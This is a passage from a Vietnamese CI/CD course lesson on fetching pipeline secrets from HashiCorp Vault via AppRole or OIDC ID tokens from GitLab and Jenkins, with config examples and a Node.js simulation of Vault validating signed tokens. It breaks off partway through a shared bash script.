<div class="callout ok"><p>↪ Đã học ở <a href="/courses/github-actions/learn?lessonSlug=ga-6-3-oidc">GitHub Actions 6.3 — OIDC</a>: OIDC (OpenID Connect, chuẩn để một hệ thống chứng minh danh tính với hệ thống khác) cho job xin một token đã ký mô tả chính nó, rồi đổi lấy quyền sống ngắn. Claim (trường thông tin trong token) <code>aud</code> và <code>sub</code> là chỗ bên nhận quyết định tin hay không. Và ở <a href="/courses/cloud-aws/learn?lessonSlug=aws-6-3-bi-mat">Cloud AWS 6.3</a> bạn đã biết Secrets Manager và Parameter Store là gì. Bài này không dạy lại hai phần đó.</p></div>
<p>Phần mới: Jenkins và GitLab phát token khác GitHub ở đâu, Vault nhận token đó thế nào, và đường đi trọn từ pipeline tới bí mật.</p>

<h3>Cất sẵn hay xin lúc chạy</h3>
<p><strong>Kho bí mật bên ngoài</strong> (external secret store: một dịch vụ chuyên giữ bí mật, tách khỏi công cụ CI) giữ giá trị gốc, kiểm ai được đọc, và ghi lại ai đã đọc. Liên tưởng: kho credentials của Jenkins giống việc tổng đài taxi giữ sẵn chìa cổng của mọi khách trong ngăn kéo. Kho bên ngoài giống toà nhà có lễ tân: tài xế đến, đưa thẻ nhân viên, lễ tân đối chiếu rồi cho mượn <em>một</em> chìa, hết giờ thì chìa mất tác dụng.</p>
<table>
<thead><tr><th></th><th>Cất trong Jenkins / biến GitLab</th><th>Xin lúc chạy từ kho ngoài</th></tr></thead>
<tbody>
<tr><td>Giá trị gốc ở đâu</td><td>Trong công cụ CI</td><td>Trong kho bí mật</td></tr>
<tr><td>Đổi mật khẩu (xoay)</td><td>Sửa ở từng chỗ đã cất</td><td>Sửa một chỗ; build sau tự lấy bản mới</td></tr>
<tr><td>Biết ai đã đọc</td><td>Khó trả lời đầy đủ</td><td>Kho có nhật ký truy cập (phải bật và giữ)</td></tr>
<tr><td>Thêm thứ phải vận hành</td><td>Không</td><td>Có: kho phải sống, sao lưu, nâng cấp</td></tr>
<tr><td>Giá trị có vào máy chạy build không</td><td>Có</td><td><strong>Vẫn có</strong>, trong lúc bước đó chạy</td></tr>
</tbody>
</table>
<p>Dòng cuối quan trọng nhất. Kho ngoài không làm bí mật "tàng hình": lệnh deploy vẫn cầm giá trị thật, và mọi đường rò ở bài 4.3 vẫn còn nguyên. Cái thay đổi là bí mật <em>được lưu ở đâu</em> và <em>sống bao lâu</em>.</p>
<div class="lz-flow">
<div class="lz-step"><span class="lz-k">1</span><span class="lz-t">Job bắt đầu</span><span class="lz-d">Jenkins hoặc GitLab chạy bước cần bí mật.</span></div>
<div class="lz-step"><span class="lz-k">2</span><span class="lz-t">Chứng minh danh tính</span><span class="lz-d">Job trình một bằng chứng: token ký sẵn, hoặc cặp mã AppRole.</span></div>
<div class="lz-step"><span class="lz-k">3</span><span class="lz-t">Kho đối chiếu</span><span class="lz-d">Đúng người, đúng nhánh, còn hạn thì cấp token tạm kèm chính sách (policy: danh sách được đọc gì).</span></div>
<div class="lz-step"><span class="lz-k">4</span><span class="lz-t">Đọc đúng bí mật</span><span class="lz-d">Chỉ đường dẫn mà chính sách cho phép.</span></div>
<div class="lz-step"><span class="lz-k">5</span><span class="lz-t">Dùng rồi bỏ</span><span class="lz-d">Lệnh chạy xong, token tạm bị thu hồi hoặc tự hết hạn.</span></div>
</div>

<h3>Bí mật số 0: xin được vào kho thì lấy gì để xin?</h3>
<p>Muốn đọc kho, job phải chứng minh nó là ai. Nếu bằng chứng ấy lại là một mật khẩu cất trong Jenkins, bạn mới chỉ đổi mười bí mật thành một bí mật mở được cả mười. Người ta gọi đó là <strong>secret zero</strong> (bí mật số 0: bí mật đầu tiên dùng để lấy mọi bí mật khác). Có ba cách trả lời:</p>
<div class="lz-stack">
<div class="lz-layer"><span class="lz-k">Cặp mã cất sẵn</span><span class="lz-v">AppRole của Vault: <code>role_id</code> (mã vai trò) và <code>secret_id</code> (mã bí mật). Vẫn phải cất một thứ trong CI; bù lại giới hạn được thời hạn và số lần dùng.</span></div>
<div class="lz-layer"><span class="lz-k">Danh tính của máy</span><span class="lz-v">Máy chạy build là máy ảo hay pod trên cloud đã được gắn vai trò (role). Không cất gì, nhưng <em>mọi</em> job chạy trên máy đó đều hưởng quyền ấy.</span></div>
<div class="lz-layer"><span class="lz-k">Danh tính của job</span><span class="lz-v">OIDC: công cụ CI ký một token cho đúng job này. Không cất gì, và kho phân biệt được project, nhánh, job.</span></div>
</div>
<p>Cách thứ ba hẹp nhất. Nhưng nó đòi kho phải <em>kiểm được chữ ký</em> của Jenkins hay GitLab, tức là lấy được khoá công khai của bên phát hành. Lát nữa ta sẽ thấy đây là chỗ hay vướng với Jenkins nội bộ.</p>

<h3>Đường 1: Jenkins + plugin HashiCorp Vault với AppRole</h3>
<p><strong>HashiCorp Vault</strong> là một kho bí mật tự cài được. Plugin (phần cắm thêm) HashiCorp Vault của Jenkins thêm step <code>withVault</code>: đăng nhập vào Vault bằng một credential loại Vault App Role, đọc các giá trị bạn khai, đặt vào biến môi trường chỉ trong khối.</p>
<pre><code class="language-text">pipeline {
  agent { label 'linux' }
  stages {
    stage('Deploy staging') {
      steps {
        withVault([
          configuration: [vaultUrl: 'https://vault.labflow.test:8200',
                          vaultCredentialId: 'labflow-approle',
                          engineVersion: 2],
          vaultSecrets: [[path: 'secret/labflow/staging', engineVersion: 2,
            secretValues: [[envVar: 'DATABASE_URL', vaultKey: 'DATABASE_URL']]]]
        ]) {
          sh './ci/deploy.sh'
        }
      }
    }
  }
}</code></pre>
<div class="callout warn"><p><strong>Chưa chạy trong bài (máy soạn không có Jenkins, Groovy, Vault) — trên máy bạn, cần thấy:</strong> stage xanh, <code>deploy.sh</code> nhận biến <code>DATABASE_URL</code>, và nếu lỡ in giá trị ra thì log thường hiện <code>****</code>. <strong>Đạt khi:</strong> đổi giá trị trong Vault rồi build lại mà không sửa gì trong Jenkins, bước deploy nhận giá trị mới.</p></div>
<p>Đọc ba chỗ: <code>vaultUrl</code> là địa chỉ kho; <code>vaultCredentialId</code> là ID credential trong Jenkins (đây chính là bí mật số 0); <code>secretValues</code> nối khoá trong Vault (<code>vaultKey</code>) với tên biến (<code>envVar</code>). Cấu hình đặt được ở mức toàn cục, folder hoặc job; mức job thắng folder, folder thắng toàn cục. Trang plugin viết rằng bí mật "nói chung" được che trong log. Chữ "nói chung" đó là lý do bài 4.3 vẫn còn nguyên giá trị.</p>
<p>Phía Vault, quản trị viên tạo AppRole như sau. Khối này cũng cho thấy hai thứ bạn sẽ nghe ở công ty: <strong>bí mật động</strong> (dynamic secret: kho tạo tài khoản mới cho mỗi lần xin) và lệnh đọc của AWS Secrets Manager.</p>
<pre><code class="language-bash"># AppRole: cặp "mã vai trò + mã bí mật" cho máy
vault auth enable approle
vault write auth/approle/role/labflow-ci token_policies=labflow-staging secret_id_ttl=720h token_ttl=20m token_max_ttl=30m
vault read auth/approle/role/labflow-ci/role-id
vault write -f auth/approle/role/labflow-ci/secret-id

# bí mật động: mỗi lần đọc ra một tài khoản CSDL mới, có hạn
# (cần cấu hình database secrets engine trước)
vault read database/creds/my-role

# AWS Secrets Manager: đọc một bí mật (quyền secretsmanager:GetSecretValue)
aws secretsmanager get-secret-value --secret-id labflow/staging/db --query SecretString --output text</code></pre>
<div class="callout warn"><p><strong>Chưa chạy trong bài (máy soạn không có Vault, không dùng tài khoản AWS) — trên máy bạn, cần thấy:</strong> lệnh đọc <code>role-id</code> trả một mã; lệnh tạo <code>secret-id</code> trả một mã khác. Đọc <code>database/creds/my-role</code> trả tên người dùng, mật khẩu, kèm <code>lease_id</code> và <code>lease_duration</code> (thời hạn thuê). <strong>Đạt khi:</strong> đọc hai lần ra hai tài khoản khác nhau. Lệnh AWS cần tài khoản của chính bạn và một bí mật đã tạo.</p></div>
<p><strong>Lease</strong> (hợp đồng thuê có hạn) là cách Vault quản bí mật động: hết hạn thì tài khoản bị thu hồi, muốn dùng tiếp phải gia hạn. Kho kiểu khoá–giá trị (KV) không cấp lease: giá trị tĩnh đọc ra thì vẫn là giá trị tĩnh.</p>
<div class="callout warn"><p><strong><code>secret_id</code> cất trong Jenkins cũng hết hạn.</strong> Lần nào <code>withVault</code> cũng đăng nhập bằng đúng <code>secret_id</code> đã lưu trong credential <code>labflow-approle</code>. <code>secret_id_ttl=720h</code> là khoảng 30 ngày; quá hạn thì mọi build đều không đăng nhập được. Vì vậy phải có quy trình cấp lại, có người phụ trách và lời nhắc <em>trước</em> hạn: chạy <code>vault write -f auth/approle/role/labflow-ci/secret-id</code>, cập nhật giá trị mới vào credential <code>labflow-approle</code>, rồi chạy một build để kiểm. Cũng đừng giới hạn số lần dùng (<code>secret_id_num_uses</code>) cho một giá trị cất tĩnh: hết lượt là hỏng y như hết hạn.</p><p>TTL rất ngắn như <code>10m</code> chỉ dùng được khi có một bên tin cậy cấp <code>secret_id</code> mới cho <em>từng lần chạy</em> và đưa cho đúng job đó. Credential cất một lần trong Jenkins không làm được việc này.</p></div>

<h3>Đường 2: GitLab và Jenkins tự ký token cho job (OIDC)</h3>
<p>Với GitLab, bạn khai <code>id_tokens</code> trong job. GitLab đặt vào biến đó một JWT (JSON Web Token: chuỗi ba phần gồm đầu, nội dung, chữ ký) ký bằng RS256. Từ khoá này có ở cả gói Free.</p>
<pre><code class="language-yaml">stages:
  - deploy

deploy-staging:
  stage: deploy
  tags: [labflow]              # runner có sẵn bash, curl, jq
  id_tokens:
    VAULT_ID_TOKEN:
      aud: https://vault.labflow.test
  variables:
    VAULT_ADDR: https://vault.labflow.test:8200
    VAULT_ROLE: labflow-staging
    SECRET_PATH: secret/data/labflow/staging
  script:
    - ./ci/lay-bi-mat.sh ./ci/deploy.sh
  rules:
    - if: '$CI_COMMIT_BRANCH == "main"'</code></pre>
<div class="callout warn"><p><strong>Chưa chạy trong bài (máy soạn không có GitLab Runner) — trên project GitLab.com của bạn, cần thấy:</strong> job nhận biến <code>VAULT_ID_TOKEN</code>. Địa chỉ <code>vault.labflow.test</code> là ví dụ: phải thay bằng Vault mà runner gọi tới được và Vault đó lấy được khoá công khai của GitLab. <strong>Đạt khi:</strong> (sau khi đã cho Vault tin GitLab, xem ngay dưới) job trên <code>main</code> đã được bảo vệ đọc được bí mật, còn ở nhánh khác job <em>không xuất hiện</em>. Muốn thấy chính Vault từ chối: trên một nhánh thử không được bảo vệ, tạm bỏ <code>rules</code> (giữ <code>VAULT_ADDR</code> thật), đổi script thành <code>./ci/lay-bi-mat.sh true</code> để không deploy gì, chạy, thấy đăng nhập bị từ chối, rồi khôi phục tệp. Nếu job cứ ở trạng thái pending, hãy xem runner đó có phải chỉ nhận nhánh được bảo vệ không.</p></div>
<div class="callout danger"><p><strong><code>rules</code> không phải lớp bảo mật.</strong> Nó chỉ quyết định GitLab có tạo job hay không, và người đẩy nhánh sửa được nó trong <code>.gitlab-ci.yml</code> của nhánh đó. Lớp chặn thật là <code>bound_claims</code> trong vai trò ở Vault: nó nằm trong kho, người đẩy mã không với tới.</p></div>
<h4>Cho Vault tin GitLab thật</h4>
<p>Muốn nhận token của job, Vault phải biết lấy khoá công khai ở đâu và chấp nhận bên phát hành nào. <code>oidc_discovery_url</code> là địa chỉ để Vault tự lấy khoá; <code>bound_issuer</code> phải bằng đúng claim <code>iss</code> trong token. Hai tệp chính sách và vai trò được trình bày ở mục "Vai trò phía kho".</p>
<pre><code class="language-bash"># chạy trên một Vault THẬT mà runner gọi tới được (không phải Vault -dev trên laptop)
vault auth enable jwt
vault write auth/jwt/config oidc_discovery_url="https://gitlab.com" bound_issuer="https://gitlab.com"
vault policy write labflow-staging chinh-sach.hcl
# trước đó thay "project_id": "42" trong vai-tro.json bằng ID project của bạn
vault write auth/jwt/role/labflow-staging @vai-tro.json
# bỏ qua dòng kế tiếp nếu secret/ đã bật KV v2
# nếu đường này đã có bí mật thật thì KHÔNG chạy kv put, vì giá trị giả sẽ ghi đè
vault secrets enable -path=secret kv-v2
vault kv put secret/labflow/staging DATABASE_URL=gia-tri-gia-de-thu</code></pre>
<div class="callout warn"><p><strong>Chưa chạy trong bài (máy soạn không có Vault, không có GitLab Runner).</strong> Ba chỗ phải khớp: (1) <code>project_id</code> <code>42</code> là ví dụ, phải thay bằng ID thật của project; (2) <code>aud:</code> trong <code>.gitlab-ci.yml</code> phải khớp <code>bound_audiences</code> của vai trò, ở đây cả hai là <code>https://vault.labflow.test</code>; (3) GitLab tự cài thì thay <code>https://gitlab.com</code> ở cả hai chỗ bằng địa chỉ máy của bạn. Trang Vault của GitLab ghi <code>bound_issuer</code> trong ví dụ không có <code>https://</code>, còn ID token mẫu thì có; nếu gặp lỗi issuer, hãy giải mã <code>iss</code> của một token thật và chép đúng chuỗi đó.</p></div>
<p>Các trường đáng nhớ trong token của GitLab, theo trang tài liệu ID token:</p>
<table>
<thead><tr><th>Claim</th><th>Nói gì</th><th>Ví dụ</th></tr></thead>
<tbody>
<tr><td><code>iss</code></td><td>Ai phát hành</td><td>Địa chỉ GitLab của bạn</td></tr>
<tr><td><code>aud</code></td><td>Token này dành cho ai</td><td>Giá trị bạn khai ở <code>aud:</code></td></tr>
<tr><td><code>sub</code></td><td>Job này là ai (dạng mặc định)</td><td><code>project_path:nhom/labflow:ref_type:branch:ref:main</code></td></tr>
<tr><td><code>project_id</code></td><td>Số định danh project</td><td><code>42</code></td></tr>
<tr><td><code>ref</code>, <code>ref_type</code></td><td>Nhánh hay tag nào</td><td><code>main</code>, <code>branch</code></td></tr>
<tr><td><code>ref_protected</code></td><td>Nhánh/tag có được bảo vệ không</td><td><code>true</code></td></tr>
<tr><td><code>exp</code></td><td>Hết hạn lúc nào</td><td>Bằng timeout của job nếu có khai; không khai thì 5 phút</td></tr>
</tbody>
</table>
<p>Với <strong>Jenkins</strong>, lõi không tự phát token kiểu này; bạn cài plugin <strong>OpenID Connect Provider</strong>. Nó thêm hai loại credential: "OpenID Connect id token" (dạng chuỗi) và "OpenID Connect id token as file" (dạng tệp). Bạn gắn bằng đúng <code>withCredentials</code> đã học ở bài 4.2. Mỗi lần gắn là một token mới cho build đó:</p>
<pre><code class="language-text">pipeline {
  agent { label 'linux' }
  environment {
    VAULT_ADDR  = 'https://vault.labflow.test:8200'
    VAULT_ROLE  = 'labflow-staging-jenkins'
    SECRET_PATH = 'secret/data/labflow/staging'
    VAULT_AUTH_PATH = 'jwt-jenkins'
  }
  stages {
    stage('Deploy staging') {
      when { branch 'main' }
      steps {
        withCredentials([string(credentialsId: 'labflow-oidc-vault', variable: 'VAULT_ID_TOKEN')]) {
          sh './ci/lay-bi-mat.sh ./ci/deploy.sh'
        }
      }
    }
  }
}</code></pre>
<div class="callout warn"><p><strong>Chưa chạy trong bài (máy soạn không có Jenkins) — trên máy bạn, cần thấy:</strong> credential <code>labflow-oidc-vault</code> tạo trong kho với loại id token, <code>aud</code> khớp với vai trò phía Vault; build nhận một chuỗi ba phần ngăn bằng dấu chấm (đừng in ra). <strong>Đạt khi:</strong> (đã cấu hình mount <code>jwt-jenkins</code> ở dưới) bước <code>lay-bi-mat.sh</code> đăng nhập được mà trong Jenkins không có mật khẩu Vault nào.</p></div>
<p><code>when { branch 'main' }</code> cần job <strong>Multibranch Pipeline</strong>; job Pipeline thường sẽ skip (bỏ qua) stage này.</p>
<p>Khác biệt lớn nhất so với GitHub và GitLab: <code>sub</code> mặc định của Jenkins là <strong>địa chỉ URL của job</strong> (và có thể chỉnh claim). Vì vậy vai trò phía kho cho Jenkins phải viết riêng, ví dụ <code>labflow-staging-jenkins</code>; không dùng lại vai trò của GitLab. Cách an toàn để viết: giải mã một token thật của job, đọc <code>sub</code>, rồi chép đúng chuỗi đó.</p>
<p>Thêm một vai trò thôi <strong>chưa đủ</strong>. Cấu hình của một auth mount (chỗ bật một phương thức đăng nhập, ở một đường dẫn riêng) chỉ giữ một nguồn khoá và một <code>bound_issuer</code>. Jenkins có bên phát hành và khoá khác GitLab, nên thường cần <em>mount riêng</em>:</p>
<div class="lz-stack">
<div class="lz-layer"><span class="lz-k">auth/jwt</span><span class="lz-v">Tin issuer và khoá của GitLab. Vai trò <code>labflow-staging</code>. Đăng nhập tại <code>/v1/auth/jwt/login</code>.</span></div>
<div class="lz-layer"><span class="lz-k">auth/jwt-jenkins</span><span class="lz-v">Tin issuer và khoá của Jenkins. Vai trò <code>labflow-staging-jenkins</code>. Đăng nhập tại <code>/v1/auth/jwt-jenkins/login</code>.</span></div>
</div>
<p>Vì thế Jenkinsfile ở trên đặt <code>VAULT_AUTH_PATH = 'jwt-jenkins'</code>; script lấy bí mật đọc biến này, không có thì dùng <code>jwt</code>. Vai trò cho Jenkins, lưu thành <code>vai-tro-jenkins.json</code>, ghim <code>sub</code> thay cho các claim của GitLab:</p>
<pre><code class="language-json">{
  "role_type": "jwt",
  "user_claim": "sub",
  "bound_audiences": ["https://vault.labflow.test"],
  "bound_claims": {
    "sub": "https://jenkins.labflow.test/job/labflow/job/main/"
  },
  "token_policies": ["labflow-staging"],
  "token_ttl": "10m",
  "token_explicit_max_ttl": "15m"
}</code></pre>
<pre><code class="language-bash"># mount riêng cho Jenkins, nằm cạnh mount jwt của GitLab
vault auth enable -path=jwt-jenkins jwt
# dùng đúng issuer URI mà Jenkins hiển thị; Vault phải gọi tới được địa chỉ đó
vault write auth/jwt-jenkins/config oidc_discovery_url="https://jenkins.labflow.test/oidc" bound_issuer="https://jenkins.labflow.test/oidc"
vault write auth/jwt-jenkins/role/labflow-staging-jenkins @vai-tro-jenkins.json</code></pre>
<div class="callout warn"><p><strong>Các lệnh này chưa chạy trong bài (máy soạn không có Jenkins, Vault).</strong> <code>jenkins.labflow.test</code> và đường dẫn job là ví dụ. Mặc định issuer thường là <code>https://YOUR_JENKINS_HOST/oidc</code>; hãy chép đúng issuer URI mà credential hiển thị. Audience của credential phải là <code>https://vault.labflow.test</code> để khớp <code>bound_audiences</code>. Chính sách <code>labflow-staging</code> phải được nạp trước.</p></div>

<h3>Vai trò phía kho: nơi quyết định thật sự nằm</h3>
<p>Token đã ký chỉ nói "tôi là job X". Cho hay không là do <strong>role</strong> (vai trò) cấu hình ở kho. Đây là <code>vai-tro.json</code> và <code>chinh-sach.hcl</code> (chính sách viết bằng HCL, ngôn ngữ cấu hình của HashiCorp):</p>
<pre><code class="language-json">{
  "role_type": "jwt",
  "user_claim": "sub",
  "bound_audiences": ["https://vault.labflow.test"],
  "bound_claims": {
    "project_id": "42",
    "ref_protected": "true",
    "ref_type": "branch",
    "ref": "main"
  },
  "token_policies": ["labflow-staging"],
  "token_ttl": "10m",
  "token_explicit_max_ttl": "15m"
}</code></pre>
<pre><code class="language-text">path "secret/data/labflow/staging" {
  capabilities = ["read"]
}</code></pre>
<div class="lz-map">
<div class="lz-node"><span class="lz-badge">1</span><div class="lz-nbody"><div class="lz-ntitle">Chữ ký đúng?</div><div class="lz-nsub">Kiểm bằng khoá công khai của bên phát hành. Sửa một ký tự là hỏng.</div></div></div>
<div class="lz-node"><span class="lz-badge">2</span><div class="lz-nbody"><div class="lz-ntitle">Còn hạn, đúng iss?</div><div class="lz-nsub"><code>exp</code> chưa qua, đúng bên phát hành đã khai.</div></div></div>
<div class="lz-node"><span class="lz-badge">3</span><div class="lz-nbody"><div class="lz-ntitle">Đúng aud?</div><div class="lz-nsub"><code>bound_audiences</code> chặn token xin cho dịch vụ khác. Token có <code>aud</code> thì vai trò phải khai khớp.</div></div></div>
<div class="lz-node"><span class="lz-badge">4</span><div class="lz-nbody"><div class="lz-ntitle">Đúng claim?</div><div class="lz-nsub"><code>bound_claims</code>: đúng project, đúng nhánh, nhánh được bảo vệ.</div></div></div>
<div class="lz-node"><span class="lz-badge">5</span><div class="lz-nbody"><div class="lz-ntitle">Được đọc gì?</div><div class="lz-nsub"><code>token_policies</code> trỏ tới chính sách: ở đây chỉ đọc một đường dẫn staging.</div></div></div>
</div>
<p>Một chi tiết hay làm người mới mất cả buổi: với kho KV phiên bản 2, đường dẫn trong chính sách và trong API có thêm <code>data/</code> (<code>secret/data/labflow/staging</code>), còn lệnh <code>vault kv put</code> thì bạn gõ <code>secret/labflow/staging</code>.</p>

<h3>Chạy thử từng bước: ai được vào, ai bị chặn</h3>
<p>Máy soạn không có Vault. Ta mô phỏng bằng Node, còn chữ ký RSA là thật. Cần lab ở <a href="/courses/jenkins-gitlab-ci/learn?lessonSlug=jgc-0-1-lab">bài 0.1</a> (Node 22 trở lên, <code>bash</code>, <code>curl</code>, <code>jq</code>, <code>openssl</code>; Windows dùng WSL). Tạo thư mục <code>jgc-lab/b44</code>, lưu <code>vai-tro.json</code>, <code>chinh-sach.hcl</code> ở trên, rồi <code>ky-token.mjs</code> (đóng vai GitLab ký token):</p>
<pre><code class="language-javascript">// Đóng vai "bên phát hành": ký một ID token (JWT) bằng khoá riêng RSA.
import crypto from 'node:crypto';

export const ISSUER = 'http://127.0.0.1:20420';
export const taoKhoa = () =&gt; crypto.generateKeyPairSync('rsa', { modulusLength: 2048 });
const b64 = (o) =&gt; Buffer.from(JSON.stringify(o)).toString('base64url');

// Tên claim và dạng chuỗi sub theo trang ID token authentication của GitLab
export function claim({ nhanh = 'main', baoVe = true, projectId = '42', duongDan = 'nhom/labflow',
  aud = 'https://vault.labflow.test', gio = Math.floor(Date.now() / 1000), song = 300 } = {}) {
  return {
    iss: ISSUER, aud, iat: gio, nbf: gio, exp: gio + song,
    sub: &#96;project_path:&#36;{duongDan}:ref_type:branch:ref:&#36;{nhanh}&#96;,
    project_id: projectId, ref: nhanh, ref_type: 'branch', ref_protected: String(baoVe),
  };
}

export function ky(noiDung, khoaRieng) {
  const dau = &#96;&#36;{b64({ alg: 'RS256', typ: 'JWT' })}.&#36;{b64(noiDung)}&#96;;
  return &#96;&#36;{dau}.&#36;{crypto.sign('RSA-SHA256', Buffer.from(dau), khoaRieng).toString('base64url')}&#96;;
}</code></pre>
<p><code>vault-gia.mjs</code> đóng vai kho, mở năm cửa kiểm đúng thứ tự trong sơ đồ:</p>
<pre><code class="language-javascript">// MÔ PHỎNG một phần nhỏ API của Vault. Đọc đúng vai-tro.json và chinh-sach.hcl.
import fs from 'node:fs';
import http from 'node:http';
import crypto from 'node:crypto';
import { ISSUER } from './ky-token.mjs';

const doc = (t) =&gt; fs.readFileSync(new URL(t, import.meta.url), 'utf8');
const vaiTro = JSON.parse(doc('vai-tro.json'));
const duongDuocDoc = [...doc('chinh-sach.hcl').matchAll(/path "([^"]+)"/g)].map((m) =&gt; m[1]);

export function moVaultGia(khoaCongKhai, dongHo = () =&gt; Date.now()) {
  const kho = { 'secret/data/labflow/staging': { DATABASE_URL: 'gia-' + 'a'.repeat(20) },
    'secret/data/labflow/production': { DATABASE_URL: 'gia-' + 'b'.repeat(20) } };
  const phien = new Map(); // token Vault -&gt; thời điểm hết hạn (ms)

  // trả về lý do từ chối, hoặc null nếu ID token đạt mọi điều kiện
  function soat(jwt) {
    const [h, p, s] = jwt.split('.');
    if (!crypto.verify('RSA-SHA256', Buffer.from(&#96;&#36;{h}.&#36;{p}&#96;), khoaCongKhai, Buffer.from(s, 'base64url')))
      return 'chữ ký không khớp';
    const c = JSON.parse(Buffer.from(p, 'base64url'));
    if (c.iss !== ISSUER) return 'iss không khớp';
    if (c.exp * 1000 &lt;= dongHo()) return 'ID token đã hết hạn (exp)';
    if (!vaiTro.bound_audiences.includes(c.aud)) return 'aud không khớp';
    for (const [ten, muon] of Object.entries(vaiTro.bound_claims))
      if (c[ten] !== muon) return &#96;claim &#36;{ten} không khớp&#96;;
    return null;
  }

  const may = http.createServer(async (req, res) =&gt; {
    let than = '';
    for await (const m of req) than += m;
    const tra = (ma, o) =&gt; { res.writeHead(ma, { 'content-type': 'application/json' }); res.end(o ? JSON.stringify(o) : ''); };
    if (req.method === 'POST' &amp;&amp; req.url === '/v1/auth/jwt/login') {
      const lyDo = soat(JSON.parse(than).jwt);
      if (lyDo) return tra(400, { errors: [lyDo] });
      const token = 'phien-' + crypto.randomBytes(8).toString('hex');
      const giay = parseInt(vaiTro.token_ttl, 10) * 60; // vai-tro.json ghi theo phút
      phien.set(token, dongHo() + giay * 1000);
      return tra(200, { auth: { client_token: token, lease_duration: giay } });
    }
    const token = req.headers['x-vault-token'];
    if (!(phien.get(token) &gt; dongHo())) return tra(403, { errors: ['permission denied'] });
    if (req.url === '/v1/auth/token/revoke-self') { phien.delete(token); return tra(204); }
    const duong = req.url.slice('/v1/'.length);
    if (!duongDuocDoc.includes(duong)) return tra(403, { errors: ['permission denied'] });
    return tra(200, { data: { data: kho[duong] } });
  });
  return { may, kho };
}</code></pre>
<p><code>01-doi-token.mjs</code> đem sáu token khác nhau đến gõ cửa:</p>
<pre><code class="language-javascript">// Ai đổi được ID token lấy token Vault? Chữ ký RSA là thật, Vault là mô phỏng.
import { taoKhoa, claim, ky, ISSUER } from './ky-token.mjs';
import { moVaultGia } from './vault-gia.mjs';

let lech = 0; // đồng hồ giả, để không phải ngồi chờ 11 phút
const { publicKey, privateKey } = taoKhoa();
const { may } = moVaultGia(publicKey, () =&gt; Date.now() + lech);
await new Promise((ok) =&gt; may.listen(20420, '127.0.0.1', ok));

const dangNhap = async (jwt) =&gt; {
  const r = await fetch(&#96;&#36;{ISSUER}/v1/auth/jwt/login&#96;, { method: 'POST',
    body: JSON.stringify({ role: 'labflow-staging', jwt }) });
  return { ma: r.status, than: await r.json() };
};
const suaTrom = (jwt) =&gt; { // đổi ref trong payload mà không ký lại
  const [h, p, s] = jwt.split('.');
  const c = { ...JSON.parse(Buffer.from(p, 'base64url')), ref: 'main', ref_protected: 'true' };
  return &#96;&#36;{h}.&#36;{Buffer.from(JSON.stringify(c)).toString('base64url')}.&#36;{s}&#96;;
};

try {
  console.log('MÔ PHỎNG (không phải Vault thật) — quy tắc theo trang JWT/OIDC auth method của Vault');
  const ca = [
    ['nhánh main được bảo vệ', ky(claim(), privateKey)],
    ['nhánh feature/thu-nghiem', ky(claim({ nhanh: 'feature/thu-nghiem', baoVe: false }), privateKey)],
    ['project khác (id 99)', ky(claim({ projectId: '99', duongDan: 'ke-la/labflow' }), privateKey)],
    ['token xin cho dịch vụ khác', ky(claim({ aud: 'https://gitlab.com' }), privateKey)],
    ['token cũ 10 phút', ky(claim({ gio: Math.floor(Date.now() / 1000) - 600 }), privateKey)],
    ['sửa payload thành main', suaTrom(ky(claim({ nhanh: 'x', baoVe: false }), privateKey))],
  ];
  let phien;
  for (const [ten, jwt] of ca) {
    const { ma, than } = await dangNhap(jwt);
    if (ma === 200) phien = than.auth;
    console.log(&#96;&#36;{ten.padEnd(28)} HTTP &#36;{ma} &#36;{ma === 200 ? &#96;-&gt; token Vault sống &#36;{than.auth.lease_duration} giây&#96; : &#96;-&gt; &#36;{than.errors[0]}&#96;}&#96;);
  }
  const doc = async (moi) =&gt; (await fetch(&#96;&#36;{ISSUER}/v1/secret/data/labflow/&#36;{moi}&#96;,
    { headers: { 'x-vault-token': phien.client_token } })).status;
  console.log('dùng token Vault vừa nhận:');
  console.log(&#96;  đọc staging:                 HTTP &#36;{await doc('staging')}&#96;);
  console.log(&#96;  đọc production:              HTTP &#36;{await doc('production')}&#96;);
  lech = 11 * 60 * 1000;
  console.log(&#96;  đọc staging sau 11 phút giả: HTTP &#36;{await doc('staging')}&#96;);
} finally {
  may.closeAllConnections();
  may.close();
}</code></pre>
<p>Chạy <code>node 01-doi-token.mjs</code>. Output chạy thật trên máy soạn:</p>
<div class="out">MÔ PHỎNG (không phải Vault thật) — quy tắc theo trang JWT/OIDC auth method của Vault
nhánh main được bảo vệ       HTTP 200 -&gt; token Vault sống 600 giây
nhánh feature/thu-nghiem     HTTP 400 -&gt; claim ref_protected không khớp
project khác (id 99)         HTTP 400 -&gt; claim project_id không khớp
token xin cho dịch vụ khác   HTTP 400 -&gt; aud không khớp
token cũ 10 phút             HTTP 400 -&gt; ID token đã hết hạn (exp)
sửa payload thành main       HTTP 400 -&gt; chữ ký không khớp
dùng token Vault vừa nhận:
  đọc staging:                 HTTP 200
  đọc production:              HTTP 403
  đọc staging sau 11 phút giả: HTTP 403</div>
<ul>
<li>Chỉ dòng đầu vào được. Nhánh lạ bị chặn vì <code>ref_protected</code>, project lạ vì <code>project_id</code>, dù cả hai token đều có chữ ký hợp lệ của "GitLab". <strong>Chữ ký đúng chưa đủ.</strong></li>
<li>Token vào được vẫn chỉ đọc được staging. Đọc production nhận 403.</li>
<li>Sau 11 phút (đồng hồ giả), token Vault chết. Ai nhặt được nó trong một tệp cũ cũng không dùng được.</li>
</ul>
<p>Mô phỏng <strong>giữ đúng</strong>: kiểm chữ ký, <code>iss</code>, <code>exp</code>, <code>aud</code>, <code>bound_claims</code> khớp chính xác, thời hạn và đường dẫn chính sách. Nó <strong>bỏ qua</strong>: lấy khoá qua discovery (trang công bố khoá), khớp kiểu glob (ký tự đại diện), <code>capabilities</code> khác <code>read</code>, nhật ký kiểm toán, niêm phong kho.</p>

<h3>Script lấy bí mật dùng chung cho cả hai nền</h3>
<p>Cả Jenkins lẫn GitLab đều đưa token vào một biến môi trường. Nên một script là đủ cho cả hai; khác nhau chỉ ở các biến, trong đó có đường mount <code>VAULT_AUTH_PATH</code> (mặc định <code>jwt</code>). <code>lay-bi-mat.sh</code>:</p>
<pre><code class="language-bash">#!/usr/bin/env bash
# Đổi ID token lấy token Vault, đọc bí mật, chạy lệnh được giao, rồi thu hồi.
set -euo pipefail
set +x
: "&#36;{VAULT_ADDR:?thieu VAULT_ADDR}" "&#36;{VAULT_ROLE:?thieu VAULT_ROLE}"
: "&#36;{VAULT_ID_TOKEN:?thieu VAULT_ID_TOKEN}" "&#36;{SECRET_PATH:?thieu SECRET_PATH}"
export VAULT_ROLE VAULT_ID_TOKEN

